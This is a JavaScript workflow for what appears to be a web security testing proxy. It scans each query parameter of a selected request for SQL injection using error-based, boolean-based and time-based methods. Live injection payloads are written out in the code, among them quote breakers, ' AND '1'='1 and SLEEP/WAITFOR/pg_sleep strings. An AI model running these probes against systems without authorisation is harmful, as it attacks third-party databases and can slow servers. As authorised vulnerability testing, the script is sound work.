/**
 * ============================================================================
 *  ACTIVE WORKFLOW — SQL Injection Prober (error + boolean + time based)
 * ============================================================================
 *  WHAT IT DOES
 *    For each query parameter of the selected request, runs three detection
 *    techniques — the same ones a human/sqlmap uses:
 *      1. ERROR-BASED  : inject ' and " and see if a DB error appears.
 *      2. BOOLEAN-BASED: compare a TRUE condition vs a FALSE condition response
 *                        length; a consistent difference => injectable.
 *      3. TIME-BASED   : inject a SLEEP/WAITFOR and measure the delay (works even
 *                        when there is no visible output — "blind" SQLi).
 *
 *  HOW TO RUN
 *    Right-click request -> Run workflow -> SQLi Prober.
 *    Build: Active Start -> Javascript(this) -> Active End.
 *
 *  ⚠ Time-based payloads deliberately make the DB sleep ~5s. Authorised targets
 *     only; avoid on fragile production systems.
 *
 *  @param {HttpInput} input
 *  @param {SDK} sdk
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("SQLi Prober: no request."); return; }

  const bodyToString = (body) => {
    if (!body) return "";
    try { if (typeof body.toText === "function") return body.toText(); } catch (e) {}
    try { if (typeof body.toRaw === "function") return sdk.asString(body.toRaw()); } catch (e) {}
    try { return sdk.asString(body); } catch (e) {}
    return String(body);
  };

  const SQL_ERRORS = /SQL syntax.*MySQL|valid MySQL result|PostgreSQL.*ERROR|Microsoft SQL Server|Unclosed quotation mark|ORA-\d{5}|SQLite\/JDBCDriver|sqlite3\.OperationalError|com\.mysql\.jdbc|PSQLException|quoted string not properly terminated/i;

  const sendWithParam = async (paramName, payload, baseValue) => {
    const spec = request.toSpec();
    const query = request.getQuery() || "";
    const parts = query.split("&").filter(Boolean);
    let replaced = false;
    const rebuilt = parts.map((p) => {
      const eq = p.indexOf("=");
      const name = eq === -1 ? p : p.slice(0, eq);
      const val = eq === -1 ? "" : p.slice(eq + 1);
      if (name === paramName) {
        replaced = true;
        const base = baseValue !== undefined ? baseValue : val;
        return name + "=" + encodeURIComponent(base + payload);
      }
      return p;
    });
    if (!replaced) rebuilt.push(paramName + "=" + encodeURIComponent(payload));
    const newQuery = rebuilt.join("&");
    try { spec.setQuery(newQuery); }
    catch (e) { try { spec.setPath(request.getPath() + "?" + newQuery); } catch (e2) {} }
    const t0 = Date.now();
    const res = await sdk.requests.send(spec);
    const ms = Date.now() - t0;
    return { res, ms };
  };

  const query = request.getQuery() || "";
  const params = query.split("&").filter(Boolean).map((p) => {
    const eq = p.indexOf("=");
    return { name: eq === -1 ? p : p.slice(0, eq), value: eq === -1 ? "" : decodeURIComponent(p.slice(eq + 1)) };
  });
  if (!params.length) { sdk.console.log("SQLi Prober: no query params."); return; }

  for (const { name, value } of params) {
    // ---------- 1) ERROR-BASED ----------
    for (const q of [`'`, `"`, `')`, `';`]) {
      try {
        const { res } = await sendWithParam(name, q, value);
        const body = bodyToString(res.response.getBody());
        if (SQL_ERRORS.test(body)) {
          sdk.console.log(`[SQLi/error] param "${name}" -> DB error on ${q}`);
          await sdk.findings.create({
            title: `SQL injection (error-based) — param "${name}"`,
            description:
              `Injecting ${JSON.stringify(q)} into "${name}" on ${request.getPath()} produced a database error. ` +
              `Confirm/exploit with sqlmap or payloads/sqli/. Fix: parameterised queries (prepared statements).`,
            reporter: "Active: SQLi Prober (error)",
            request: res.request,
          });
          break;
        }
      } catch (e) {}
    }

    // ---------- 2) BOOLEAN-BASED ----------
    try {
      const t = await sendWithParam(name, `' AND '1'='1`, value);
      const f = await sendWithParam(name, `' AND '1'='2`, value);
      const lenT = bodyToString(t.res.response.getBody()).length;
      const lenF = bodyToString(f.res.response.getBody()).length;
      const codeT = t.res.response.getCode();
      const codeF = f.res.response.getCode();
      // A meaningful, consistent difference between TRUE and FALSE => injectable.
      if (lenT > 0 && Math.abs(lenT - lenF) > Math.max(30, lenT * 0.05) || codeT !== codeF) {
        sdk.console.log(`[SQLi/bool] param "${name}" TRUE len=${lenT}(${codeT}) FALSE len=${lenF}(${codeF})`);
        await sdk.findings.create({
          title: `SQL injection (boolean-based) — param "${name}"`,
          description:
            `Param "${name}" on ${request.getPath()}: a TRUE condition (' AND '1'='1) and FALSE ` +
            `condition (' AND '1'='2) produced different responses (len ${lenT} vs ${lenF}, ` +
            `code ${codeT} vs ${codeF}). Confirm manually to rule out caching/randomness. ` +
            `Fix: prepared statements.`,
          reporter: "Active: SQLi Prober (boolean)",
          request: t.res.request,
        });
      }
    } catch (e) {}

    // ---------- 3) TIME-BASED (blind) ----------
    const timePayloads = [
      `' OR SLEEP(5)-- -`,            // MySQL
      `'; WAITFOR DELAY '0:0:5'-- -`, // MSSQL
      `' || pg_sleep(5)-- -`,         // PostgreSQL
      `" OR SLEEP(5)-- -`,
    ];
    for (const p of timePayloads) {
      try {
        const { ms } = await sendWithParam(name, p, value);
        if (ms >= 4500) {
          sdk.console.log(`[SQLi/time] param "${name}" delayed ${ms}ms on ${p}`);
          await sdk.findings.create({
            title: `SQL injection (time-based blind) — param "${name}"`,
            description:
              `Param "${name}" on ${request.getPath()} delayed the response by ${ms}ms when injected ` +
              `with ${JSON.stringify(p)} (expected ~5000ms sleep). Strong blind-SQLi signal. ` +
              `Confirm with a second timing and sqlmap. Fix: prepared statements + least-privilege DB user.`,
            reporter: "Active: SQLi Prober (time)",
            request: request,
          });
          break;
        }
      } catch (e) {}
    }
  }
  sdk.console.log("SQLi Prober: done.");
}
